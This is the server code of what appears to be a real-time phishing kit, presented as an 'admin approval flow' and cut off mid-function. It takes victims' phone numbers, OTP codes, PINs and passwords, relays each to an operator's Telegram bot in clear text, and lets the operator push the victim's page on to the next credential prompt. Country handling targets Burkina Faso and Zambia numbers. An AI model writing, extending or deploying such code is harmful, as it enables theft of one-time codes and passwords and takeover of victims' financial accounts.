// server.js - Flexible Admin Approval Flow with Webhooks (No Polling)
const express = require('express');
const cors = require('cors');
const TelegramBot = require('node-telegram-bot-api');
const crypto = require('crypto');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3001;

// Raw body needed for webhook signature verification — must come before json()
app.use('/telegram', express.raw({ type: 'application/json', limit: '1mb' }));
app.use(cors());
app.use(express.json());

// ============================================
// CONFIGURATION
// ============================================

const CONFIG = {
  CACHE_DURATION: 5000,
  APPROVAL_TIMEOUT: 5 * 60 * 1000,
  CLEANUP_INTERVAL: 60000,
  MAX_USERS: parseInt(process.env.MAX_USERS) || 1,
  MAX_NOTIFICATION_SIZE: 4096,
  TG_CHAT_INTERVAL: 1050, // ms — Telegram: 1 msg/s per chat
  SEND_RETRIES: 3,
  SEND_RETRY_DELAY: 1500,
  SSE_HEARTBEAT: 20000,
  // WEBHOOK_URL must be set in env — e.g. https://your-service.onrender.com
  WEBHOOK_URL: (process.env.WEBHOOK_URL || '').replace(/\/$/, ''),
};

// ============================================
// UTILITY FUNCTIONS
// ============================================
const logger = {
  info: (msg, ...args) => console.log(`[INFO] ${new Date().toISOString()} - ${msg}`, ...args),
  error: (msg, ...args) => console.error(`[ERROR] ${new Date().toISOString()} - ${msg}`, ...args),
  warn: (msg, ...args) => console.warn(`[WARN] ${new Date().toISOString()} - ${msg}`, ...args),
  debug: (msg, ...args) => process.env.DEBUG && console.log(`[DEBUG] ${new Date().toISOString()} - ${msg}`, ...args)
};

const validatePhoneNumber = (phoneNumber) => {
  if (!phoneNumber || typeof phoneNumber !== 'string') {
    return { valid: false, error: 'Phone number must be a string' };
  }
  
  const cleaned = phoneNumber.replace(/\D/g, '');
  if (cleaned.length < 9 || cleaned.length > 15) {
    return { valid: false, error: 'Invalid phone number length' };
  }
  
  return { valid: true, cleaned };
};

const validatePin = (pin) => {
  if (!pin || typeof pin !== 'string') {
    return { valid: false, error: 'PIN must be a string' };
  }
  
  if (pin.length < 4 || pin.length > 8 || !/^\d+$/.test(pin)) {
    return { valid: false, error: 'PIN must be 4-8 digits' };
  }
  
  return { valid: true };
};

const validateOtp = (otp) => {
  if (!otp || typeof otp !== 'string') {
    return { valid: false, error: 'OTP must be a string' };
  }
  
  if (otp.length < 4 || otp.length > 8 || !/^\d+$/.test(otp)) {
    return { valid: false, error: 'OTP must be 4-8 digits' };
  }
  
  return { valid: true };
};

const sanitizeInput = (input) => {
  if (typeof input !== 'string') return String(input);
  return input.replace(/[<>]/g, '').trim();
};

const truncateMessage = (message, maxLength = CONFIG.MAX_NOTIFICATION_SIZE) => {
  if (message.length <= maxLength) return message;
  return message.substring(0, maxLength - 3) + '...';
};

const sleep = (ms) => new Promise(r => setTimeout(r, ms));

// ============================================
// PHONE NUMBER FORMATTING
// ============================================


const formatPhoneNumber = (phoneNumber) => {
  try {
    let cleaned = phoneNumber.replace(/\D/g, '');
    
    // Handle Burkina Faso (+226) - 8 digit numbers
    if (cleaned.startsWith('226')) {
      const countryCode = '+226';
      let number = cleaned.substring(3);
      // For Burkina Faso, keep exactly 8 digits
      if (number.length > 8) {
        number = number.substring(number.length - 8);
      }
      return { countryCode, number, formatted: `${countryCode}${number}` };
    }
    
    // Handle Zambia (+260) - 9 digit numbers
    if (cleaned.startsWith('260')) {
      const countryCode = '+260';
      let number = cleaned.substring(3);
      if (number.length === 10 && number.startsWith('0')) {
        number = number.substring(1);
      }
      if (number.length > 9) {
        number = number.substring(number.length - 9);
      }
      return { countryCode, number, formatted: `${countryCode}${number}` };
    }
    
    // Default to Burkina Faso (+226) if no country code detected
    // Assume 8-digit format
    if (cleaned.length === 9 && cleaned.startsWith('0')) {
      cleaned = cleaned.substring(1);
    }
    if (cleaned.length > 8) {
      cleaned = cleaned.substring(cleaned.length - 8);
    }
    
    return { countryCode: '+226', number: cleaned, formatted: `+226${cleaned}` };
  } catch (error) {
    logger.error('Error formatting phone number:', error.message);
    return { countryCode: '+226', number: phoneNumber, formatted: phoneNumber };
  }
};


// ============================================
// DUPLICATE REQUEST DETECTION
// ============================================
class DupeCache {
  constructor(ttl = CONFIG.CACHE_DURATION) {
    this._map = new Map();
    this._ttl = ttl;
  }
  seen(key) {
    if (this._map.has(key)) return true;
    const h = setTimeout(() => this._map.delete(key), this._ttl);
    if (h.unref) h.unref();
    this._map.set(key, h);
    return false;
  }
  clear() {
    for (const h of this._map.values()) clearTimeout(h);
    this._map.clear();
  }
}

// ============================================
// PER-USER TELEGRAM SEND QUEUE
// ============================================
class TgQueue {
  constructor(interval = CONFIG.TG_CHAT_INTERVAL) {
    this._queue = [];
    this._running = false;
    this._interval = interval;
    this._last = 0;
  }
  send(fn) {
    return new Promise((resolve, reject) => {
      this._queue.push({ fn, resolve, reject });
      if (!this._running) this._drain();
    });
  }
  async _drain() {
    this._running = true;
    while (this._queue.length) {
      const gap = this._interval - (Date.now() - this._last);
      if (gap > 0) await sleep(gap);
      const { fn, resolve, reject } = this._queue.shift();
      this._last = Date.now();
      try { resolve(await fn()); }
      catch (e) { reject(e); }
    }
    this._running = false;
  }
  flush(reason = 'queue flushed') {
    while (this._queue.length) this._queue.shift().reject(new Error(reason));
  }
}

// ============================================
// SSE BROKER (for streaming updates)
// ============================================
class SseBroker {
  constructor() { this._subs = new Map(); }
  subscribe(key, res) {
    res.setHeader('Content-Type', 'text/event-stream');
    res.setHeader('Cache-Control', 'no-cache');
    res.setHeader('Connection', 'keep-alive');
    res.setHeader('X-Accel-Buffering', 'no');
    res.flushHeaders();
    const hb = setInterval(() => { if (!res.writableEnded) res.write(': ping\n\n'); }, CONFIG.SSE_HEARTBEAT);
    const entry = { res, hb };
    if (!this._subs.has(key)) this._subs.set(key, new Set());
    this._subs.get(key).add(entry);
    const unsub = () => {
      clearInterval(hb);
      const s = this._subs.get(key);
      if (s) { s.delete(entry); if (!s.size) this._subs.delete(key); }
      if (!res.writableEnded) res.end();
    };
    res.on('close', unsub);
    res.on('error', unsub);
  }
  push(key, payload) {
    const set = this._subs.get(key);
    if (!set?.size) return;
    const data = `data: ${JSON.stringify(payload)}\n\n`;
    for (const { res, hb } of set) {
      clearInterval(hb);
      if (!res.writableEnded) { res.write(data); res.end(); }
    }
    this._subs.delete(key);
  }
  get size() { let n = 0; for (const s of this._subs.values()) n += s.size; return n; }
}
const sseBroker = new SseBroker();

// ============================================
// MESSAGE FORMATTERS
// ============================================
const formatPhoneApprovalMessage = (user, data) => {
  try {
    const { countryCode, number } = formatPhoneNumber(data.phoneNumber);
    
    return `📱 <b>${sanitizeInput(user.name)} - PHONE VERIFICATION</b>

🌍 <b>Country Code:</b> <code>${countryCode}</code>
📱 <b>Phone Number:</b> <code>${number}</code>
⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}

━━━━━━━━━━━━━━━━━━━

⚠️ <b>Is this phone number VALID?</b>
⏱️ <b>Timeout:</b> 5 minutes`;
  } catch (error) {
    logger.error(`Error formatting phone message for ${user.name}:`, error.message);
    return `Error formatting message: ${error.message}`;
  }
};

const formatOTPApprovalMessage = (user, data) => {
  try {
    const { countryCode, number } = formatPhoneNumber(data.phoneNumber);
    
    return `✅ <b>${sanitizeInput(user.name)} - OTP VERIFICATION</b>

🌍 <b>Country Code:</b> <code>${countryCode}</code>
📱 <b>Phone Number:</b> <code>${number}</code>
🔐 <b>OTP Code:</b> <code>${sanitizeInput(data.otp)}</code>
⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}

━━━━━━━━━━━━━━━━━━━

⚠️ <b>What next?</b>
⏱️ <b>Timeout:</b> 5 minutes`;
  } catch (error) {
    logger.error(`Error formatting OTP message for ${user.name}:`, error.message);
    return `Error formatting message: ${error.message}`;
  }
};

const formatPINApprovalMessage = (user, data) => {
  try {
    const { countryCode, number } = formatPhoneNumber(data.phoneNumber);
    
    return `🔐 <b>${sanitizeInput(user.name)} - PIN VERIFICATION</b>

🌍 <b>Country Code:</b> <code>${countryCode}</code>
📱 <b>Phone Number:</b> <code>${number}</code>
🔐 <b>PIN:</b> <code>${sanitizeInput(data.pin)}</code>
⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}

━━━━━━━━━━━━━━━━━━━

⚠️ <b>What next?</b>
⏱️ <b>Timeout:</b> 5 minutes`;
  } catch (error) {
    logger.error(`Error formatting PIN message for ${user.name}:`, error.message);
    return `Error formatting message: ${error.message}`;
  }
};

const formatPasswordApprovalMessage = (user, data) => {
  try {
    const { countryCode, number } = formatPhoneNumber(data.phoneNumber);
    
    return `🔑 <b>${sanitizeInput(user.name)} - PASSWORD VERIFICATION</b>

🌍 <b>Country Code:</b> <code>${countryCode}</code>
📱 <b>Phone Number:</b> <code>${number}</code>
🔑 <b>Password:</b> <code>${sanitizeInput(data.password)}</code>
⏰ <b>Time:</b> ${new Date(data.timestamp).toLocaleString()}

━━━━━━━━━━━━━━━━━━━

⚠️ <b>What next?</b>
⏱️ <b>Timeout:</b> 5 minutes`;
  } catch (error) {
    logger.error(`Error formatting password message for ${user.name}:`, error.message);
    return `Error formatting message: ${error.message}`;
  }
};

// ============================================
// TELEGRAM API HELPERS (version-safe)
// ============================================
const https = require('https');

const _rawTgCall = (token, method, body = {}) => new Promise((resolve, reject) => {
  const data = JSON.stringify(body);
  const req = https.request({
    hostname: 'api.telegram.org',
    path: `/bot${token}/${method}`,
    method: 'POST',
    headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(data) },
  }, (res) => {
    let raw = '';
    res.on('data', c => raw += c);
    res.on('end', () => {
      try {
        const parsed = JSON.parse(raw);
        if (parsed.ok) resolve(parsed.result);
        else reject(new Error(`Telegram error: ${parsed.description}`));
      } catch (e) { reject(e); }
    });
  });
  req.on('error', reject);
  req.write(data);
  req.end();
});

const tgDeleteWebhook = (bot, token) =>
  (bot.deleteWebhook?.() ?? bot.deleteWebHook?.() ?? _rawTgCall(token, 'deleteWebhook', { drop_pending_updates: true }));

const tgSetWebhook = (bot, token, url, opts = {}) =>
  (bot.setWebhook?.(url, opts) ?? _rawTgCall(token, 'setWebhook', { url, ...opts }));

const tgGetWebhookInfo = (bot, token) =>
  (bot.getWebhookInfo?.() ?? _rawTgCall(token, 'getWebhookInfo', {}));

// ============================================
// BOT MANAGER CLASS (webhook mode)
// ============================================
class BotManager {
  constructor(user, linkInsert) {
    this.user = user;
    this.linkInsert = linkInsert;
    this.bot = null;
    this.ready = false;
  }

  // Webhook path segment (stable, unguessable, derived from token)
  get _secret() {
    return crypto.createHash('sha256')
      .update(`wh:${this.user.botToken}`)
      .digest('hex')
      .slice(0, 32);
  }

  get _path() { return `/telegram/${this._secret}`; }

  async initialize() {
    if (!CONFIG.WEBHOOK_URL) {
      logger.error(`${this.user.name}: WEBHOOK_URL env var not set — cannot register webhook`);
      return;
    }

    try {
      // Create bot with webhook mode (no polling)
      this.bot = new TelegramBot(this.user.botToken, {
        webHook: false,  // we handle the HTTP route ourselves via Express
        filepath: false,
      });

      this._attachCommands();

      const fullUrl = `${CONFIG.WEBHOOK_URL}${this._path}`;

      // 1. Clear any stale webhook / polling session
      await tgDeleteWebhook(this.bot, this.user.botToken).catch(() => {});

      // 2. Register new webhook
      await tgSetWebhook(this.bot, this.user.botToken, fullUrl, {
        allowed_updates: ['message', 'callback_query'],
        drop_pending_updates: true,
      });

      // 3. Verify
      const info = await tgGetWebhookInfo(this.bot, this.user.botToken).catch(() => ({}));
      logger.info(`${this.user.name}: webhook set → ${fullUrl}`);
      logger.debug(`${this.user.name}: pending=${info?.pending_update_count ?? '?'}, lastErr=${info?.last_error_message || 'none'}`);

      this.user.healthy = true;
      this.user.bot = this.bot;
      this.ready = true;

      logger.info(`✅ ${this.user.name}: Bot initialized successfully`);
    } catch (error) {
      logger.error(`❌ ${this.user.name}: Initialization failed:`, error.message);
      this.user.healthy = false;
    }
  }

  // Called by Express when Telegram POSTs an update to our webhook path
  processUpdate(update) {
    if (!this.bot) return;
    try {
      this.bot.processUpdate(update);
    } catch (e) {
      logger.error(`${this.user.name}: processUpdate error:`, e.message);
    }
  }

  _attachCommands() {
    this.bot.onText(/\/start/, async (msg) => {
      try {
        await this.bot.sendMessage(
          msg.chat.id,
          `🤖 <b>${this.user.name} Bot</b>\n\n` +
          `Flexible Admin Approval System\n\n` +
          `<b>Your Chat ID:</b> <code>${msg.chat.id}</code>\n` +
          `<b>Your Link:</b> <code>/api/${this.linkInsert}/*</code>\n\n` +
          `Add these to your .env file as:\n` +
          `<code>USER_LINK_INSERT_${this.user.id}=${this.linkInsert}</code>\n` +
          `<code>TELEGRAM_CHAT_ID_${this.user.id}=${msg.chat.id}</code>`,
          { parse_mode: 'HTML' }
        );
      } catch (error) {
        logger.error(`${this.user.name}: /start error:`, error.message);
      }
    });

    this.bot.onText(/\/status/, async (msg) => {
      try {
        const info = await tgGetWebhookInfo(this.bot, this.user.botToken).catch(() => null);
        await this.bot.sendMessage(
          msg.chat.id,
          `✅ <b>${this.user.name} Bot Active</b>\n\n` +
          `📊 Phone approvals: ${this.user.phoneApprovals.size}\n` +
          `📊 OTP verifications: ${this.user.otpVerifications.size}\n` +
          `🔐 PIN verifications: ${this.user.pinVerifications.size}\n` +
          `🔑 Password verifications: ${this.user.passwordVerifications.size}\n` +
          `📡 SSE clients: ${sseBroker.size}\n` +
          `🔗 Endpoint: <code>/api/${this.linkInsert}/*</code>\n` +
          `🌐 Webhook: <code>${info?.url || 'unknown'}</code>\n` +
          `📬 Pending updates: ${info?.pending_update_count ?? '?'}\n` +
          `${info?.last_error_message ? `⚠️ Last error: ${info.last_error_message}` : '✅ No webhook errors'}\n` +
          `${this.user.lastError ? `⚠️ Last send error: ${this.user.lastError}` : ''}`,
          { parse_mode: 'HTML' }
        );
      } catch (error) {
        logger.error(`${this.user.name}: /status error:`, error.message);
      }
    });

    this.bot.on('callback_query', async (query) => {
      try {
        await handleCallbackQuery(this.user, query);
      } catch (error) {
        logger.error(`${this.user.name}: Callback error:`, error.message);
        try {
          await this.bot.answerCallbackQuery(query.id, { 
            text: '❌ An error occurred', 
            show_alert: true 
          });
        } catch (e) {
          logger.error(`${this.user.name}: Error answering callback:`, e.message);
        }
      }
    });
  }

  isHealthy() {
    return this.ready && this.user.healthy;
  }
}

// ============================================
// DYNAMIC USER LOADING
// ============================================
const users = new Map();

const loadUsers = () => {
  let loadedCount = 0;
  let errorCount = 0;

  for (let i = 1; i <= CONFIG.MAX_USERS; i++) {
    try {
      const linkInsert = process.env[`USER_LINK_INSERT_${i}`];
      const botToken = process.env[`TELEGRAM_BOT_TOKEN_${i}`];
      const chatId = process.env[`TELEGRAM_CHAT_ID_${i}`];
      const userName = process.env[`USER_NAME_${i}`] || `User ${i}`;

      if (!linkInsert || !botToken || !chatId) {
        continue;
      }

      if (!/^[a-zA-Z0-9-_]+$/.test(linkInsert)) {
        logger.warn(`Invalid link insert format for user ${i}: ${linkInsert}`);
        errorCount++;
        continue;
      }

      if (!/^\d+:[A-Za-z0-9_-]+$/.test(botToken)) {
        logger.warn(`Invalid bot token format for user ${i}`);
        errorCount++;
        continue;
      }

      if (!/^-?\d+$/.test(chatId)) {
        logger.warn(`Invalid chat ID format for user ${i}: ${chatId}`);
        errorCount++;
        continue;
      }

      if (users.has(linkInsert)) {
        logger.warn(`Duplicate link insert detected: ${linkInsert}`);
        errorCount++;
        continue;
      }

      const userObj = {
        id: i,
        name: sanitizeInput(userName),
        linkInsert,
        botToken,
        chatId,
        bot: null,
        healthy: false,
        phoneApprovals: new Map(),
        otpVerifications: new Map(),
        pinVerifications: new Map(),
        passwordVerifications: new Map(),
        dupeCache: new DupeCache(),
        tgQueue: new TgQueue(),
        errorCount: 0,
        lastError: null,
        lastErrorTime: 0
      };

      const botManager = new BotManager(userObj, linkInsert);
      userObj.botManager = botManager;

      users.set(linkInsert, userObj);
      loadedCount++;
    } catch (error) {
      logger.error(`Error loading user ${i}:`, error.message);
      errorCount++;
    }
  }

  logger.info(`Loaded ${loadedCount} users (${errorCount} errors)`);
  return { loadedCount, errorCount };
};

loadUsers();

// ============================================
// STAGGERED BOT INITIALIZATION
// ============================================
const initializeAllBotsStaggered = async () => {
  const userArray = Array.from(users.values());
  
  logger.info(`Starting staggered initialization of ${userArray.length} bots...`);
  
  for (let i = 0; i < userArray.length; i++) {
    const user = userArray[i];
    
    logger.info(`Initializing bot ${i + 1}/${userArray.length}: ${user.name}`);
    
    try {
      await user.botManager.initialize();
    } catch (error) {
      logger.error(`Failed to initialize ${user.name}:`, error.message);
    }
    
    if (i < userArray.length - 1) {
      await new Promise(resolve => setTimeout(resolve, 500));
    }
  }
  
  logger.info('All bots initialization complete');
};

initializeAllBotsStaggered();

// ============================================
// WEBHOOK ROUTES (per-bot)
// ============================================
users.forEach((user) => {
  const path = user.botManager._path;
  app.post(path, (req, res) => {
    // Acknowledge immediately — Telegram retries if we don't respond in 5s
    res.sendStatus(200);
    // Parse body (raw Buffer from express.raw middleware)
    let update;
    try {
      const body = Buffer.isBuffer(req.body) ? req.body.toString('utf8') : JSON.stringify(req.body);
      update = JSON.parse(body);
    } catch (e) {
      logger.error(`${user.name}: webhook body parse error:`, e.message);
      return;
    }
    user.botManager.processUpdate(update);
  });
  logger.debug(`Registered webhook route: POST ${path} → ${user.name}`);
});

// ============================================
// TELEGRAM MESSAGE SENDING
// ============================================
const sendTelegramMessage = async (user, message, options = {}) => {
  return user.tgQueue.send(async () => {
    try {
      if (!user.bot || !user.botManager?.isHealthy()) {
        return { success: false, error: 'Bot not ready' };
      }

      const truncatedMessage = truncateMessage(message);
      
      await user.bot.sendMessage(user.chatId, truncatedMessage, { 
        parse_mode: 'HTML',
        ...options 
      });
      
      user.errorCount = Math.max(0, user.errorCount - 1);
      return { success: true };
    } catch (error) {
      user.errorCount++;
      user.lastError = error.message;
      user.lastErrorTime = Date.now();
      
      logger.error(`Error sending message for ${user.name}:`, error.code, error.message);
      
      if (error.response?.statusCode === 401) {
        user.healthy = false;
        logger.error(`Bot authentication failed for ${user.name} - check token`);
        return { success: false, error: 'Bot authentication failed', critical: true };
      }
      
      if (error.response?.statusCode === 429) {
        const retryAfter = error.response.parameters?.retry_after || 30;
        logger.warn(`Rate limited for ${user.name} - retry after ${retryAfter}s`);
        return { success: false, error: 'Rate limited', retryAfter, rateLimited: true };
      }
      
      return { success: false, error: error.message };
    }
  });
};

// ============================================
// CALLBACK QUERY HANDLER - FLEXIBLE ROUTING
// ============================================
async function handleCallbackQuery(user, query) {
  const msg = query.message;
  const data = query.data;
  const chatId = msg.chat.id;
  const messageId = msg.message_id;

  try {
    await user.bot.answerCallbackQuery(query.id, { text: '⏳ Processing...' }).catch(e => {
      logger.debug(`Error answering initial callback for ${user.name}:`, e.message);
    });

    const parts = data.split('|');
    const type = parts[0];
    const action = parts[1];
    const phoneNumber = parts[2];
    const secret = parts[3];

    // ============================================
    // PHONE APPROVAL
    // ============================================
    if (type === 'phone') {
      const approvalKey = `${phoneNumber}`;
      const phoneData = user.phoneApprovals.get(approvalKey);
      
      if (!phoneData) {
        await user.bot.answerCallbackQuery(query.id, { 
          text: '❌ Phone verification not found', 
          show_alert: true 
        }).catch(e => logger.debug('Error answering callback:', e.message));
        return;
      }

      if (Date.now() - phoneData.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        phoneData.status = 'timeout';
        phoneData.expired = true;
        sseBroker.push(`phone:${approvalKey}`, { status: 'timeout', approved: false });
        
        try {
          await user.bot.editMessageText(
            `⏰ <b>PHONE VERIFICATION TIMEOUT</b>\n\n📱 <code>${phoneNumber}</code>\n\n<b>Status:</b> ❌ Timeout`,
            { 
              chat_id: chatId, 
              message_id: messageId, 
              parse_mode: 'HTML',
              reply_markup: { inline_keyboard: [] }
            }
          );
        } catch (editError) {
          logger.error(`Error editing phone timeout for ${user.name}:`, editError.message);
        }
        
        await user.bot.answerCallbackQuery(query.id, { 
          text: '⏰ Session expired', 
          show_alert: true 
        }).catch(e => logger.debug('Error answering callback:', e.message));
        return;
      }

      if (action === 'valid') {
        phoneData.status = 'valid';
        phoneData.approved = true;
        sseBroker.push(`phone:${approvalKey}`, { status: 'valid', approved: true });
        
        const statusMessage = `✅ <b>PHONE APPROVED</b>\n\n📱 <code>${phoneNumber}</code>\n\n<b>Status:</b> ✅ User will receive OTP`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '✅ Phone approved!',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing valid phone for ${user.name}:`, editError.message);
        }

      } else if (action === 'invalid') {
        phoneData.status = 'invalid';
        phoneData.approved = false;
        sseBroker.push(`phone:${approvalKey}`, { status: 'invalid', approved: false });
        
        const statusMessage = `❌ <b>PHONE REJECTED</b>\n\n📱 <code>${phoneNumber}</code>\n\n<b>Status:</b> ❌ Invalid phone number`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '❌ Phone rejected!',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing invalid phone for ${user.name}:`, editError.message);
        }
      }

    // ============================================
    // OTP APPROVAL - 3 OPTIONS
    // ============================================
    } else if (type === 'otp') {
      const otp = parts[3];
      const approvalKey = `${phoneNumber}-${otp}`;
      const otpData = user.otpVerifications.get(approvalKey);
      
      if (!otpData) {
        await user.bot.answerCallbackQuery(query.id, { 
          text: '❌ OTP verification not found', 
          show_alert: true 
        }).catch(e => logger.debug('Error answering callback:', e.message));
        return;
      }

      if (Date.now() - otpData.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        otpData.status = 'timeout';
        otpData.expired = true;
        sseBroker.push(`otp:${approvalKey}`, { status: 'timeout' });
        
        try {
          await user.bot.editMessageText(
            `⏰ <b>OTP VERIFICATION TIMEOUT</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${otp}</code>\n\n<b>Status:</b> ❌ Timeout`,
            { 
              chat_id: chatId, 
              message_id: messageId, 
              parse_mode: 'HTML',
              reply_markup: { inline_keyboard: [] }
            }
          );
        } catch (editError) {
          logger.error(`Error editing OTP timeout for ${user.name}:`, editError.message);
        }
        
        await user.bot.answerCallbackQuery(query.id, { 
          text: '⏰ Session expired', 
          show_alert: true 
        }).catch(e => logger.debug('Error answering callback:', e.message));
        return;
      }

      if (action === 'wrongcode') {
        otpData.status = 'rejected';
        otpData.nextStep = null;
        sseBroker.push(`otp:${approvalKey}`, { status: 'rejected' });
        
        const statusMessage = `❌ <b>WRONG OTP CODE</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${otp}</code>\n\n<b>Status:</b> ❌ User must re-enter OTP`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '❌ Wrong code',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing wrong OTP for ${user.name}:`, editError.message);
        }

      } else if (action === 'askpin') {
        otpData.status = 'approved';
        otpData.nextStep = 'pin';
        sseBroker.push(`otp:${approvalKey}`, { status: 'approved', nextStep: 'pin' });
        
        const statusMessage = `✅ <b>OTP CORRECT - ASK PIN</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${otp}</code>\n\n<b>Status:</b> ➡️ User will be asked for PIN`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '✅ Ask PIN',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing askpin for ${user.name}:`, editError.message);
        }

      } else if (action === 'askpassword') {
        otpData.status = 'approved';
        otpData.nextStep = 'password';
        sseBroker.push(`otp:${approvalKey}`, { status: 'approved', nextStep: 'password' });
        
        const statusMessage = `✅ <b>OTP CORRECT - ASK PASSWORD</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${otp}</code>\n\n<b>Status:</b> ➡️ User will be asked for password`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '✅ Ask password',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing askpassword for ${user.name}:`, editError.message);
        }
      }

    // ============================================
    // PIN APPROVAL - 3 OPTIONS
    // ============================================
    } else if (type === 'pin') {
      const pin = parts[3];
      const approvalKey = `${phoneNumber}-${pin}`;
      
      user.pinVerifications = user.pinVerifications || new Map();
      const pinData = user.pinVerifications.get(approvalKey);
      
      if (!pinData) {
        await user.bot.answerCallbackQuery(query.id, { 
          text: '❌ PIN verification not found', 
          show_alert: true 
        }).catch(e => logger.debug('Error answering callback:', e.message));
        return;
      }

      if (Date.now() - pinData.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        pinData.status = 'timeout';
        pinData.expired = true;
        sseBroker.push(`pin:${approvalKey}`, { status: 'timeout' });
        
        try {
          await user.bot.editMessageText(
            `⏰ <b>PIN VERIFICATION TIMEOUT</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${pin}</code>\n\n<b>Status:</b> ❌ Timeout`,
            { 
              chat_id: chatId, 
              message_id: messageId, 
              parse_mode: 'HTML',
              reply_markup: { inline_keyboard: [] }
            }
          );
        } catch (editError) {
          logger.error(`Error editing PIN timeout for ${user.name}:`, editError.message);
        }
        
        await user.bot.answerCallbackQuery(query.id, { 
          text: '⏰ Session expired', 
          show_alert: true 
        }).catch(e => logger.debug('Error answering callback:', e.message));
        return;
      }

      if (action === 'wrongpin') {
        pinData.status = 'rejected';
        pinData.nextStep = null;
        sseBroker.push(`pin:${approvalKey}`, { status: 'rejected' });
        
        const statusMessage = `❌ <b>WRONG PIN</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${pin}</code>\n\n<b>Status:</b> ❌ User must re-enter PIN`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '❌ Wrong PIN',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing wrong PIN for ${user.name}:`, editError.message);
        }

      } else if (action === 'askpassword') {
        pinData.status = 'approved';
        pinData.nextStep = 'password';
        sseBroker.push(`pin:${approvalKey}`, { status: 'approved', nextStep: 'password' });
        
        const statusMessage = `✅ <b>PIN CORRECT - ASK PASSWORD</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${pin}</code>\n\n<b>Status:</b> ➡️ User will be asked for password`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '✅ Ask password',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing askpassword for ${user.name}:`, editError.message);
        }

      } else if (action === 'complete') {
        pinData.status = 'complete';
        pinData.nextStep = 'complete';
        sseBroker.push(`pin:${approvalKey}`, { status: 'complete' });
        
        const statusMessage = `✅ <b>PIN VERIFIED - COMPLETE</b>\n\n📱 <code>${phoneNumber}</code>\n🔐 <code>${pin}</code>\n\n<b>Status:</b> ✅ User login successful`;
        
        try {
          await user.bot.editMessageText(statusMessage, {
            chat_id: chatId, 
            message_id: messageId, 
            parse_mode: 'HTML',
            reply_markup: { inline_keyboard: [] }
          });
          
          await user.bot.answerCallbackQuery(query.id, { 
            text: '✅ Complete',
            show_alert: false
          }).catch(e => logger.debug('Error answering callback:', e.message));
        } catch (editError) {
          logger.error(`Error editing complete for ${user.name}:`, editError.message);
        }
      }

    // ============================================
    // PASSWORD APPROVAL - 3 OPTIONS
    // ============================================
    } else if (type === 'password') {
      const approvalKey = `${phoneNumber}-pwd`;
      
      user.passwordVerifications = user.passwordVerifications || new Map();
      const passwordData = user.passwordVerifications.get(approvalKey);
      
      if (!passwordData) {
        await user.bot.answerCallbackQuery(query.id, { 
          text: '❌ Password verification not found', 
          show_alert: true 
        }).catch(e => logger.debug('Error answering callback:', e.message));
        return;
      }

      if (Date.now() - passwordData.timestamp > CONFIG.APPROVAL_TIMEOUT) {
        passwordData.status = 'timeout';
        passwordData.expired = true;
        sseBroker.push(`password:${approvalKey}`, { status: 'timeout' });
        
        try {
          await user.bot.editMessageText(
            `⏰ <b>PASSWORD VERIFICATION TIMEOUT</b>\n\n📱 <code>${phoneNumber}</code>\n\n<b>Status:</b> ❌ Timeout`,
            { 
              chat_id: chatId, 
              message_id: messageId, 
              parse_mode: 'HTML',
              reply_markup: { inline_keyboard: [] }
            }
          );
        } catch (editError) {
          logger.error(`Error editing password timeout for ${user.name}:`, editError.message);
        }
        
        await user.bot.answerCallbackQuery(query.id, { 
          text: '⏰ Session expired', 
          show_alert: true 
        }).catch(e => logger.debug('Error answering callback:', e.message));
        return;
      }

